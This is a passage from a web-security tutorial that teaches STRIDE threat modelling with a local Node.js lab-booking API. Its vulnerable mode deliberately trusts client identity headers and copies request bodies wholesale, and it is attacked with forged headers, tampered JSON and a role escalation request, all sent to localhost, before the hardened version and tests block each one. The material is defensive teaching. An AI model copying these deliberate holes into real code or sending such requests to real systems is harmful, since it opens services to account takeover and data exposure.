    <tr><th>Habit that FEELS enough (NOT enough)</th><th>Why it fails in real projects</th><th>What actually works (CORRECT)</th></tr>
  </thead>
  <tbody>
    <tr><td>Write a 20-page Word threat model once a year for compliance and file it away</td><td>Architecture changes every sprint; stale docs never catch new routes or feature interactions</td><td>Run a lightweight <strong>15–20 minute</strong> threat model per major feature/RFC and store a concise Markdown table next to the code</td></tr>
    <tr><td>Only run automated scanners (<code>npm audit</code>, ZAP) right before launch</td><td>Scanners find known CVEs and simple syntax bugs, not missing ownership checks or OAuth merge design flaws</td><td>Combine <strong>design-time threat modelling</strong> (blocks A06:2025 Insecure Design) with automated tests and scanners (Chapter 10)</td></tr>
    <tr><td>List 30 vague threats ("hackers might hack DB") with no owner or priority</td><td>Team feels overwhelmed, fixes nothing, and ignores the doc</td><td>Rank by <strong>asset sensitivity × likelihood</strong>, pick the top 3–6 concrete threats, and convert each into a ticket + test</td></tr>
    <tr><td>Wait for a separate Security Team to review 2 days before release</td><td>Fixing a broken design two days before deadline is painful and gets delayed or bypassed</td><td>Developers run the 20-minute STRIDE check at design time; Security Team reviews high-risk changes early</td></tr>
    <tr><td>Assume HTTPS, JWT, or hiding a button in React protects every route</td><td>None of those stops a logged-in user from tampering with JSON fields or calling an unchecked endpoint directly</td><td>Map every <strong>trust boundary</strong> explicitly and enforce auth, authorization, validation, and logging on the server</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Trap — "We already did threat modelling in Week 1, so we don't need to touch it again until graduation / next year."</strong> Most severe design bugs do not appear on Day 1 — they sneak in during Sprint 4 when someone adds "Sign in with Google", a "Share via public link" toggle, a presigned upload route, or a background cleanup job (just like the Facebook 2018 View As + video uploader collision). Treat your threat model as a <strong>living 1-page note</strong>: whenever a pull request adds a new entry point, touches authentication/permissions, handles files/payments, or connects a new third-party service, spend ten minutes updating the DFD and re-running STRIDE.</p></div>

<h3>Hands-on step by step: turn STRIDE into running Node.js code, exploits, fixes, and tests</h3>
<p>Threat modelling sticks when you watch it catch real bugs in code you can run. Remember the <strong>ethical rule from Lessons 0.8 and 0.1</strong>: every script below runs <strong>100% locally inside your own Node.js process</strong> (using local <code>http://127.0.0.1</code> Request objects and in-memory data — zero network traffic). Never run attack payloads, header spoofing, or burst scripts against any website, API, or server you do not own or have written authorization to test.</p>
<p>All three scripts run on <strong>Node.js 22+</strong> (Mac, Windows, or Linux) with <strong>zero external packages</strong> and <strong>no experimental flags</strong> — using only built-in Web Standard <code>Request</code>/<code>Response</code>, <code>node:crypto</code>, <code>node:url</code>, and <code>node:test</code>.</p>

<h4>Step 1 — Run a "Threat Model as Code" audit over LabFlow's attack surface</h4>
<p>Save this as <code>01-ban-do-be-mat-va-stride.mjs</code> and run <code>node 01-ban-do-be-mat-va-stride.mjs</code>. Instead of keeping your threat model buried in a forgotten slide deck, this compact (~90-line) Node.js script declares LabFlow's <strong>assets</strong>, <strong>trust boundary</strong>, and <strong>entry points</strong>, then runs a mini STRIDE rule checker before and after hardening:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 1: Mini Threat Model as Code for LabFlow (Node 22+, zero dependencies).</span>
<span class="tok-comment">// Maps Assets -&gt; Attack Surface (Trust Boundary crossings) -&gt; STRIDE gap report.</span>

const labFlowModel = {
  appName: 'LabFlow (University Lab Booking API)',
  trustBoundary: 'Internet (Browser / Mobile Client) -&gt; API Server',
  assets: [
    { id: 'session_secret', name: 'Session signing secret', sensitivity: 'CRITICAL' },
    { id: 'booking_records', name: 'Lab booking records &amp; notes', sensitivity: 'HIGH' },
    { id: 'approval_state', name: 'Booking approval integrity', sensitivity: 'HIGH' },
    { id: 'api_availability', name: 'API uptime &amp; rate budget', sensitivity: 'MEDIUM' },
  ],
  entryPoints: [
    {
      route: 'POST /api/bookings',
      touches: ['booking_records', 'approval_state', 'api_availability'],
      acceptsBody: true,
      sensitiveAction: true,
      controls: ['signed_session'], <span class="tok-comment">// Missing: input_allowlist, rate_limit, audit_log</span>
    },
    {
      route: 'GET /api/bookings/:id',
      touches: ['booking_records', 'api_availability'],
      acceptsBody: false,
      sensitiveAction: false,
      controls: ['signed_session'], <span class="tok-comment">// Missing: owner_check, rate_limit</span>
    },
    {
      route: 'POST /api/bookings/:id/approve',
      touches: ['approval_state', 'api_availability'],
      acceptsBody: false,
      sensitiveAction: true,
      controls: [], <span class="tok-comment">// Missing: signed_session, server_role_check, audit_log, rate_limit</span>
    },
  ],
};

<span class="tok-comment">// Simple illustrative STRIDE rule engine: checks baseline controls on each boundary-crossing route</span>
const STRIDE_RULES = [
  { code: 'S', name: 'Spoofing', required: 'signed_session', fix: 'Verify server-signed session/token (never trust client identity headers)' },
  { code: 'T', name: 'Tampering', required: 'input_allowlist', onlyWithBody: true, fix: 'Allowlist body fields &amp; validate bounds on the server' },
  { code: 'R', name: 'Repudiation', required: 'audit_log', onlySensitive: true, fix: 'Write structured audit log (actorId, action, targetId, timestamp)' },
  { code: 'I', name: 'Information Disclosure', required: 'owner_check', onlyPathsMatching: /:id$/, fix: 'Check resource owner or role before returning record' },
  { code: 'D', name: 'Denial of Service', required: 'rate_limit', fix: 'Enforce payload size cap &amp; per-actor rate limit' },
  { code: 'E', name: 'Elevation of Privilege', required: 'server_role_check', onlyPathsMatching: /&#92;/approve$/, fix: 'Enforce lecturer role from verified server session, not client headers' },
];

function auditStride(model) {
  const findings = [];
  for (const ep of model.entryPoints) {
    const [, path] = ep.route.split(' ');
    for (const rule of STRIDE_RULES) {
      if (rule.onlyWithBody &amp;&amp; !ep.acceptsBody) continue;
      if (rule.onlySensitive &amp;&amp; !ep.sensitiveAction) continue;
      if (rule.onlyPathsMatching &amp;&amp; !rule.onlyPathsMatching.test(path)) continue;
      if (!ep.controls.includes(rule.required)) {
        findings.push({
          route: ep.route,
          stride: &#96;[&#36;{rule.code}] &#36;{rule.name}&#96;,
          missingControl: rule.required,
          mitigation: rule.fix,
        });
      }
    }
  }
  return findings;
}

console.log(&#96;=== THREAT MODEL: &#36;{labFlowModel.appName} ===&#96;);
console.log(&#96;Trust boundary: &#36;{labFlowModel.trustBoundary}&#96;);
console.log('Assets:');
for (const a of labFlowModel.assets) {
  console.log(&#96;  - [&#36;{a.sensitivity}] &#36;{a.id}: &#36;{a.name}&#96;);
}

const beforeFindings = auditStride(labFlowModel);
console.log(&#96;&#92;n[BEFORE HARDENING] Unmitigated STRIDE threats found: &#36;{beforeFindings.length}&#96;);
for (const f of beforeFindings) {
  console.log(&#96;  ! &#36;{f.stride} on &#36;{f.route}&#96;);
  console.log(&#96;    Missing: &#36;{f.missingControl} -&gt; Fix: &#36;{f.mitigation}&#96;);
}

<span class="tok-comment">// Apply the mitigations discovered during the 20-minute threat model session</span>
labFlowModel.entryPoints[0].controls.push('input_allowlist', 'rate_limit', 'audit_log');
labFlowModel.entryPoints[1].controls.push('owner_check', 'rate_limit');
labFlowModel.entryPoints[2].controls.push('signed_session', 'server_role_check', 'audit_log', 'rate_limit');

const afterFindings = auditStride(labFlowModel);
console.log(&#96;&#92;n[AFTER HARDENING] Unmitigated STRIDE threats found: &#36;{afterFindings.length}&#96;);</code></pre>
<div class="out">=== THREAT MODEL: LabFlow (University Lab Booking API) ===
Trust boundary: Internet (Browser / Mobile Client) -&gt; API Server
Assets:
  - [CRITICAL] session_secret: Session signing secret
  - [HIGH] booking_records: Lab booking records &amp; notes
  - [HIGH] approval_state: Booking approval integrity
  - [MEDIUM] api_availability: API uptime &amp; rate budget

[BEFORE HARDENING] Unmitigated STRIDE threats found: 9
  ! [T] Tampering on POST /api/bookings
    Missing: input_allowlist -&gt; Fix: Allowlist body fields &amp; validate bounds on the server
  ! [R] Repudiation on POST /api/bookings
    Missing: audit_log -&gt; Fix: Write structured audit log (actorId, action, targetId, timestamp)
  ! [D] Denial of Service on POST /api/bookings
    Missing: rate_limit -&gt; Fix: Enforce payload size cap &amp; per-actor rate limit
  ! [I] Information Disclosure on GET /api/bookings/:id
    Missing: owner_check -&gt; Fix: Check resource owner or role before returning record
  ! [D] Denial of Service on GET /api/bookings/:id
    Missing: rate_limit -&gt; Fix: Enforce payload size cap &amp; per-actor rate limit
  ! [S] Spoofing on POST /api/bookings/:id/approve
    Missing: signed_session -&gt; Fix: Verify server-signed session/token (never trust client identity headers)
  ! [R] Repudiation on POST /api/bookings/:id/approve
    Missing: audit_log -&gt; Fix: Write structured audit log (actorId, action, targetId, timestamp)
  ! [D] Denial of Service on POST /api/bookings/:id/approve
    Missing: rate_limit -&gt; Fix: Enforce payload size cap &amp; per-actor rate limit
  ! [E] Elevation of Privilege on POST /api/bookings/:id/approve
    Missing: server_role_check -&gt; Fix: Enforce lecturer role from verified server session, not client headers

[AFTER HARDENING] Unmitigated STRIDE threats found: 0</div>
<p>Look closely at what just happened: before writing a single database query, our 20-minute STRIDE audit surfaced <strong>9 baseline-control findings</strong> across just three routes — and gave us an exact checklist to implement and test. Notice that this mini rule engine is purely illustrative: <strong>9 rule findings do not equal 9 confirmed vulnerabilities</strong>; they are automated prompts reminding engineers to verify controls in context (for example, rule <code>T</code> only triggers when <code>acceptsBody: true</code>, so bodyless endpoints like <code>POST /api/bookings/:id/approve</code> are not falsely flagged for body allowlisting).</p>

<h4>Step 2 — Exploit all 6 STRIDE threats on the vulnerable API, then watch the hardened version block every one</h4>
<p>Now let's see those six threats fire in live code. Save this as <code>02-pha-va-va-tu-stride.mjs</code> and run <code>node 02-pha-va-va-tu-stride.mjs</code>. The script builds LabFlow's mini API with Web Standard <code>Request</code>/<code>Response</code> and runs all six STRIDE attacks first against the vulnerable version (<code>hardened=false</code>) and then against the hardened version (<code>hardened=true</code>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 2: Break &amp; fix all 6 STRIDE threats on a local LabFlow mini-API.</span>
<span class="tok-comment">// Runs 100% locally in Node 22+ using Web Standard Request/Response + node:crypto.</span>

import { createHmac, timingSafeEqual } from 'node:crypto';
import { pathToFileURL } from 'node:url';

<span class="tok-comment">// Demo-only shortcut: in production, read secrets from process.env (Ch 7), add expiry (exp),</span>
<span class="tok-comment">// and check session/roleVersion in DB/Redis (Ch 4) — a role embedded in a token goes stale on role changes.</span>
const SESSION_SECRET = 'demo_labflow_local_secret_key_2026';

export function signToken(userId, role) {
  const payload = &#96;&#36;{userId}:&#36;{role}&#96;;
  const sig = createHmac('sha256', SESSION_SECRET).update(payload).digest('hex');
  return &#96;&#36;{payload}:&#36;{sig}&#96;;
}

export function verifyToken(token) {
  if (typeof token !== 'string') return null;
  const parts = token.split(':');
  if (parts.length !== 3) return null;
  const [userId, role, providedSig] = parts;
  const expectedSig = createHmac('sha256', SESSION_SECRET)
    .update(&#96;&#36;{userId}:&#36;{role}&#96;)
    .digest('hex');
  const a = Buffer.from(providedSig, 'utf8');
  const b = Buffer.from(expectedSig, 'utf8');
  if (a.length !== b.length || !timingSafeEqual(a, b)) return null;
  return { userId, role };
}

<span class="tok-comment">// Note: 'hardened' is a teaching switch so one file shows BEFORE vs AFTER.</span>
<span class="tok-comment">// In production code, remove the flag and always keep the hardened branch.</span>
export function createLabFlowApp({ hardened = false, maxRequests = 3, maxBodyBytes = 1024 } = {}) {
  const bookings = new Map([
    ['101', { id: '101', ownerId: 'an', room: 'Lab-A1', hours: 2, status: 'pending', note: 'SWP391 demo' }],
    ['102', { id: '102', ownerId: 'binh', room: 'Lab-B2', hours: 3, status: 'approved', note: 'Private thesis data' }],
  ]);
  const auditLogs = [];
  const rateCounts = new Map();

  async function handle(request) {
    const url = new URL(request.url);

    <span class="tok-comment">// [D] Denial of Service (part 1): enforce payload size cap before parsing</span>
    const rawBody = request.method === 'POST' ? await request.text() : '';
    if (hardened &amp;&amp; Buffer.byteLength(rawBody, 'utf8') &gt; maxBodyBytes) {
      return Response.json({ error: 'PAYLOAD_TOO_LARGE' }, { status: 413 });
    }

    <span class="tok-comment">// [S] Spoofing: verify HMAC-signed token instead of trusting client headers</span>
    let actor;
    if (hardened) {
      const auth = request.headers.get('authorization') || '';
      const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
      actor = verifyToken(token);
      if (!actor) return Response.json({ error: 'INVALID_TOKEN' }, { status: 401 });
    } else {
      <span class="tok-comment">// Vulnerable: blindly trusts headers sent by the caller</span>
      actor = {
        userId: request.headers.get('x-user-id') || 'guest',
        role: request.headers.get('x-user-role') || 'student',
      };
    }

    <span class="tok-comment">// [D] Denial of Service (part 2): rate-limit by verified actor.userId (NEVER trust client IP headers!)</span>
    if (hardened) {
      const rateKey = actor.userId;
      const count = (rateCounts.get(rateKey) || 0) + 1;
      rateCounts.set(rateKey, count);
      if (count &gt; maxRequests) {
        return Response.json({ error: 'RATE_LIMITED' }, { status: 429 });
      }
    }

    <span class="tok-comment">// Route 1: GET /api/bookings/:id  ([I] Information Disclosure / IDOR)</span>
    const getMatch = url.pathname.match(/^&#92;/api&#92;/bookings&#92;/(&#92;d+)$/);
    if (request.method === 'GET' &amp;&amp; getMatch) {
      const booking = bookings.get(getMatch[1]);
      if (!booking) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
      if (hardened &amp;&amp; booking.ownerId !== actor.userId &amp;&amp; actor.role !== 'lecturer') {
        return Response.json({ error: 'FORBIDDEN' }, { status: 403 });
      }
      return Response.json({ booking }, { status: 200 });
    }

    <span class="tok-comment">// Route 2: POST /api/bookings  ([T] Tampering / Mass Assignment)</span>
    if (request.method === 'POST' &amp;&amp; url.pathname === '/api/bookings') {
      const body = rawBody ? JSON.parse(rawBody) : {};
      if (!hardened) {
        <span class="tok-comment">// Vulnerable: copies every field directly from client body</span>
        const record = { id: '103', ownerId: actor.userId, status: 'pending', ...body };
        bookings.set(record.id, record);
        return Response.json({ booking: record }, { status: 201 });
      }
      <span class="tok-comment">// Hardened: strict field allowlist + server-controlled ownerId/status + bounds</span>
      if (typeof body.room !== 'string' || !/^Lab-[A-Z]&#92;d$/.test(body.room)) {
        return Response.json({ error: 'INVALID_ROOM' }, { status: 400 });
      }
      if (!Number.isInteger(body.hours) || body.hours &lt; 1 || body.hours &gt; 4) {
        return Response.json({ error: 'INVALID_HOURS' }, { status: 400 });
      }
      const record = {
        id: '103',
        ownerId: actor.userId,
        room: body.room,
        hours: body.hours,
        status: 'pending',
      };
      bookings.set(record.id, record);
      auditLogs.push({ actorId: actor.userId, action: 'BOOKING_CREATE', targetId: record.id });
      return Response.json({ booking: record }, { status: 201 });
    }

    <span class="tok-comment">// Route 3: POST /api/bookings/:id/approve  ([E] Elevation of Privilege + [R] Repudiation)</span>
    const approveMatch = url.pathname.match(/^&#92;/api&#92;/bookings&#92;/(&#92;d+)&#92;/approve$/);
    if (request.method === 'POST' &amp;&amp; approveMatch) {
      const booking = bookings.get(approveMatch[1]);
      if (!booking) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
      if (actor.role !== 'lecturer') {
        return Response.json({ error: 'LECTURER_ROLE_REQUIRED' }, { status: 403 });
      }
      booking.status = 'approved';
      if (hardened) {
        <span class="tok-comment">// [R] Repudiation defense: structured audit entry (never logs secrets/tokens)</span>
        auditLogs.push({ actorId: actor.userId, action: 'BOOKING_APPROVE', targetId: booking.id });
      }
      return Response.json({ booking, auditLogCount: auditLogs.length }, { status: 200 });
    }

    return Response.json({ error: 'ROUTE_NOT_FOUND' }, { status: 404 });
  }

  return { handle, auditLogs };
}

async function runRound(label, hardened) {
  console.log(&#96;&#92;n=== &#36;{label} (hardened=&#36;{hardened}) ===&#96;);
  const studentToken = signToken('an', 'student');
  const lecturerToken = signToken('dr_minh', 'lecturer');

  <span class="tok-comment">// [S] Spoofing: forged identity header / tampered token</span>
  const appS = createLabFlowApp({ hardened });
  const resS = await appS.handle(new Request('http://127.0.0.1/api/bookings/101', {
    headers: { 'x-user-id': 'dr_minh', authorization: 'Bearer an:student:0000forged' },
  }));
  console.log(&#96;[S] Spoofing       -&gt; HTTP &#36;{resS.status}&#96;, JSON.stringify(await resS.json()));

  <span class="tok-comment">// [T] Tampering: inject negative hours + self-approved status in JSON body</span>
  const appT = createLabFlowApp({ hardened });
  const resT = await appT.handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { 'x-user-id': 'an', authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: -5, status: 'approved', ownerId: 'dr_minh' }),
  }));
  console.log(&#96;[T] Tampering      -&gt; HTTP &#36;{resT.status}&#96;, JSON.stringify(await resT.json()));

  <span class="tok-comment">// [R] Repudiation: legitimate lecturer approves booking 101 -&gt; is there an audit trail?</span>
  const appR = createLabFlowApp({ hardened });
  const resR = await appR.handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { 'x-user-id': 'dr_minh', 'x-user-role': 'lecturer', authorization: &#96;Bearer &#36;{lecturerToken}&#96; },
  }));
  const dataR = await resR.json();
  console.log(&#96;[R] Repudiation    -&gt; HTTP &#36;{resR.status} auditLogCount=&#36;{dataR.auditLogCount} entry=&#36;{JSON.stringify(appR.auditLogs[0] || null)}&#96;);

  <span class="tok-comment">// [I] Information Disclosure: student 'an' reads student 'binh' booking 102</span>
  const appI = createLabFlowApp({ hardened });
  const resI = await appI.handle(new Request('http://127.0.0.1/api/bookings/102', {
    headers: { 'x-user-id': 'an', authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  console.log(&#96;[I] InfoDisclosure -&gt; HTTP &#36;{resI.status}&#96;, JSON.stringify(await resI.json()));

  <span class="tok-comment">// [D] Denial of Service: oversized body (2 KB &gt; 1 KB cap) + burst exceeding 3 reqs (even rotating x-client-ip)</span>
  const appD = createLabFlowApp({ hardened, maxRequests: 3, maxBodyBytes: 1024 });
  const resBig = await appD.handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { 'x-user-id': 'an', authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: 1, pad: 'x'.repeat(1500) }),
  }));
  const statuses = [];
  for (let i = 0; i &lt; 4; i++) {
    const r = await appD.handle(new Request('http://127.0.0.1/api/bookings/101', {
      headers: {
        'x-user-id': 'an',
        'x-client-ip': &#96;203.0.113.&#36;{i + 1}&#96;, <span class="tok-comment">// Spoofed header rotation must NOT bypass 429</span>
        authorization: &#96;Bearer &#36;{studentToken}&#96;,
      },
    }));
    statuses.push(r.status);
  }
  console.log(&#96;[D] DoS            -&gt; bigBody=HTTP &#36;{resBig.status}, burst4=&#36;{JSON.stringify(statuses)}&#96;);

  <span class="tok-comment">// [E] Elevation of Privilege: student sends x-user-role: lecturer to approve own booking</span>
  const appE = createLabFlowApp({ hardened });
  const resE = await appE.handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { 'x-user-id': 'an', 'x-user-role': 'lecturer', authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  console.log(&#96;[E] ElevPrivilege  -&gt; HTTP &#36;{resE.status}&#96;, JSON.stringify(await resE.json()));
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  await runRound('BEFORE FIX (vulnerable)', false);
  await runRound('AFTER FIX (hardened by STRIDE)', true);
}</code></pre>
<div class="out">=== BEFORE FIX (vulnerable) (hardened=false) ===
[S] Spoofing       -&gt; HTTP 200 {"booking":{"id":"101","ownerId":"an","room":"Lab-A1","hours":2,"status":"pending","note":"SWP391 demo"}}
[T] Tampering      -&gt; HTTP 201 {"booking":{"id":"103","ownerId":"dr_minh","status":"approved","room":"Lab-A1","hours":-5}}
[R] Repudiation    -&gt; HTTP 200 auditLogCount=0 entry=null
[I] InfoDisclosure -&gt; HTTP 200 {"booking":{"id":"102","ownerId":"binh","room":"Lab-B2","hours":3,"status":"approved","note":"Private thesis data"}}
[D] DoS            -&gt; bigBody=HTTP 201, burst4=[200,200,200,200]
[E] ElevPrivilege  -&gt; HTTP 200 {"booking":{"id":"101","ownerId":"an","room":"Lab-A1","hours":2,"status":"approved","note":"SWP391 demo"},"auditLogCount":0}

=== AFTER FIX (hardened by STRIDE) (hardened=true) ===
[S] Spoofing       -&gt; HTTP 401 {"error":"INVALID_TOKEN"}
[T] Tampering      -&gt; HTTP 400 {"error":"INVALID_HOURS"}
[R] Repudiation    -&gt; HTTP 200 auditLogCount=1 entry={"actorId":"dr_minh","action":"BOOKING_APPROVE","targetId":"101"}
[I] InfoDisclosure -&gt; HTTP 403 {"error":"FORBIDDEN"}
[D] DoS            -&gt; bigBody=HTTP 413, burst4=[200,200,200,429]
[E] ElevPrivilege  -&gt; HTTP 403 {"error":"LECTURER_ROLE_REQUIRED"}</div>
<p><em>Quick syntax &amp; production notes:</em> (1) The <code>hardened</code> boolean is purely a teaching switch so one file demonstrates both states; in production, delete the flag and keep only the hardened code. (2) <code>SESSION_SECRET</code> is hardcoded and the <code>userId:role:sig</code> token omits expiry/revocation <strong>strictly for this local demo</strong> — in production, load secrets from <code>process.env</code> (Chapter 7), include an <code>exp</code> timestamp, and verify session/<code>roleVersion</code> against your DB or Redis (Chapter 4), because a role embedded inside a stateless token becomes stale the moment an admin changes a user's permissions. (3) Notice the ordering for rate limiting: we verify the token first and key the counter by verified <code>actor.userId</code>, <strong>never by a client-controlled header</strong> like <code>x-client-ip</code> or raw <code>X-Forwarded-For</code> (an attacker could simply rotate that header on every request to bypass <code>429</code>); for unauthenticated routes like <code>/login</code>, key on the real TCP socket IP or a header overwritten by your trusted reverse proxy at Boundary 1. (4) <code>createHmac('sha256', SESSION_SECRET)</code> plus <code>timingSafeEqual(a, b)</code> verify signatures in constant time (always checking equal byte length first), and the final <code>import.meta.url</code> guard keeps the file quiet when Step 3 imports it for tests.</p>

<h4>Step 3 — Lock all 6 STRIDE mitigations with automated regression tests</h4>
<p>Step 4 of Adam Shostack's framework asks: <em>"Did we do a good enough job?"</em> The strongest answer in engineering is a green test suite that fails the moment someone accidentally breaks a security boundary. Save this file next to Demo 2 as <code>03-kiem-thu-stride.mjs</code> and run <code>node --test --test-reporter=spec 03-kiem-thu-stride.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 3: Security regression tests mapped 1-to-1 to every row of the STRIDE table.</span>
<span class="tok-comment">// Run with: node --test --test-reporter=spec chay/sec-0-2-mo-hinh-de-doa/03-kiem-thu-stride.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { createLabFlowApp, signToken } from './02-pha-va-va-tu-stride.mjs';

const studentToken = signToken('an', 'student');
const lecturerToken = signToken('dr_minh', 'lecturer');

test('[S] Spoofing: rejects forged token even when x-user-id header is present', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/101', {
    headers: { 'x-user-id': 'dr_minh', authorization: 'Bearer dr_minh:lecturer:bad_sig' },
  }));
  assert.equal(res.status, 401);
});

test('[T] Tampering: rejects out-of-range hours and ignores client-supplied status/ownerId', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const bad = await handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: -3 }),
  }));
  assert.equal(bad.status, 400);

  const tampered = await handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: 2, status: 'approved', ownerId: 'dr_minh' }),
  }));
  assert.equal(tampered.status, 201);
  const { booking } = await tampered.json();
  assert.equal(booking.status, 'pending');
  assert.equal(booking.ownerId, 'an');
});

test('[R] Repudiation: records structured audit log when a lecturer approves a booking', async () =&gt; {
  const { handle, auditLogs } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{lecturerToken}&#96; },
  }));
  assert.equal(res.status, 200);
  assert.equal(auditLogs.length, 1);
  assert.deepEqual(auditLogs[0], { actorId: 'dr_minh', action: 'BOOKING_APPROVE', targetId: '101' });
});

test('[I] Information Disclosure: blocks student from reading another student booking', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/102', {
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  assert.equal(res.status, 403);
});

test('[D] Denial of Service: rejects oversized body with 413 and burst traffic with 429 even when x-client-ip rotates', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true, maxRequests: 2, maxBodyBytes: 512 });
  const big = await handle(new Request('http://127.0.0.1/api/bookings', {
    method: 'POST',
    headers: { authorization: &#96;Bearer &#36;{studentToken}&#96; },
    body: JSON.stringify({ room: 'Lab-A1', hours: 1, pad: 'x'.repeat(800) }),
  }));
  assert.equal(big.status, 413);

  const r1 = await handle(new Request('http://127.0.0.1/api/bookings/101', { headers: { 'x-client-ip': '203.0.113.1', authorization: &#96;Bearer &#36;{studentToken}&#96; } }));
  const r2 = await handle(new Request('http://127.0.0.1/api/bookings/101', { headers: { 'x-client-ip': '203.0.113.2', authorization: &#96;Bearer &#36;{studentToken}&#96; } }));
  const r3 = await handle(new Request('http://127.0.0.1/api/bookings/101', { headers: { 'x-client-ip': '203.0.113.3', authorization: &#96;Bearer &#36;{studentToken}&#96; } }));
  assert.deepEqual([r1.status, r2.status, r3.status], [200, 200, 429]);
});

test('[E] Elevation of Privilege: blocks student from approving booking even with spoofed header', async () =&gt; {
  const { handle } = createLabFlowApp({ hardened: true });
  const res = await handle(new Request('http://127.0.0.1/api/bookings/101/approve', {
    method: 'POST',
    headers: { 'x-user-role': 'lecturer', authorization: &#96;Bearer &#36;{studentToken}&#96; },
  }));
  assert.equal(res.status, 403);
});</code></pre>
<div class="out">✔ [S] Spoofing: rejects forged token even when x-user-id header is present (11.529125ms)
✔ [T] Tampering: rejects out-of-range hours and ignores client-supplied status/ownerId (0.987584ms)
✔ [R] Repudiation: records structured audit log when a lecturer approves a booking (0.56875ms)
✔ [I] Information Disclosure: blocks student from reading another student booking (0.2195ms)
✔ [D] Denial of Service: rejects oversized body with 413 and burst traffic with 429 even when x-client-ip rotates (0.614125ms)
✔ [E] Elevation of Privilege: blocks student from approving booking even with spoofed header (0.222ms)
ℹ tests 6
ℹ suites 0
ℹ pass 6
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 76.790417</div>

<h4>How engineers detect missing controls &amp; tools used in industry</h4>
<ul>
  <li><strong>Manual attack-surface inventory (5 minutes on any repo):</strong> list every route file (for example grep <code>router.(get|post|put|patch|delete)</code> in Express or <code>@(Get|Post|Put|Patch|Delete)Mapping</code> in Spring Boot) and verify every single route has an entry for auth, ownership/role check, validation schema, and rate limit.</li>
  <li><strong>OWASP Threat Dragon:</strong> free open-source desktop and web tool for drawing DFDs, placing trust boundaries, and attaching STRIDE threats and mitigations to each element (stored as JSON in Git right beside your code).</li>
  <li><strong>Microsoft Threat Modeling Tool:</strong> widely used Windows tool that automatically generates STRIDE suggestions when you draw a DFD with trust boundaries.</li>
  <li><strong>Threagile &amp; OWASP pytm (Threat Modeling as Code):</strong> open-source YAML/Python tools that work on the exact same principle as Demo 1 — defining assets, boundaries, and flows in code so CI flags missing mitigations automatically.</li>
  <li><strong>OWASP Cornucopia:</strong> a physical/digital card deck teams use during sprint planning to make 20-minute STRIDE brainstorming concrete and collaborative.</li>
</ul>

<h4>On the Spring Boot / Java side</h4>
<p>If you build Java / Spring Boot backends (in university courses or enterprise OJT teams), the snippet below <strong>illustrates four of the six STRIDE controls — S, T, R, and E</strong> — using Spring Security annotations, a strict request DTO (Data Transfer Object — preventing Tampering/Mass Assignment by never binding a JPA <code>@Entity</code> directly from JSON), Bean Validation, and audit logging. Note that <strong>[I] Information Disclosure</strong> (ownership check on a <code>GET /api/bookings/{id}</code> endpoint/service) and <strong>[D] Denial of Service</strong> (request body limits and rate limiting via Nginx, Spring Cloud Gateway, or Bucket4j) live outside this short controller snippet, and this code is illustrative only (not executed in this lesson):</p>
<pre><code class="language-java"><span class="tok-comment">// Illustrative Spring Boot controller showing S, T, R, and E mitigations (not executed; I and D sit outside this snippet).</span>
<span class="tok-comment">// IMPORTANT: requires @EnableMethodSecurity on a Spring Security @Configuration class for @PreAuthorize to run.</span>
import jakarta.validation.Valid;
import jakarta.validation.constraints.*;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.security.access.prepost.PreAuthorize;
import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.core.userdetails.UserDetails;
import org.springframework.web.bind.annotation.*;

<span class="tok-comment">// [T] Tampering / Mass Assignment defense: record DTO accepts ONLY room &amp; hours (never status or ownerId)</span>
public record CreateBookingRequest(
    @NotBlank @Pattern(regexp = "^Lab-[A-Z]&#92;&#92;d$") String room,
    @Min(1) @Max(4) int hours
) {}

@RestController
@RequestMapping("/api/bookings")
public class BookingController {
    private static final Logger auditLog = LoggerFactory.getLogger("SECURITY_AUDIT");

    @PostMapping
    public BookingDto create(
            @Valid @RequestBody CreateBookingRequest body,
            @AuthenticationPrincipal UserDetails user) { <span class="tok-comment">// [S] Verified principal from Spring Security</span>
        <span class="tok-comment">// Owner comes from authenticated user; status is always forced to "pending" in service layer</span>
        return bookingService.createPending(user.getUsername(), body.room(), body.hours());
    }

    @PostMapping("/{id}/approve")
    @PreAuthorize("hasRole('LECTURER')") <span class="tok-comment">// [E] Server-side role check (needs @EnableMethodSecurity)</span>
    public BookingDto approve(
            @PathVariable Long id,
            @AuthenticationPrincipal UserDetails lecturer) {
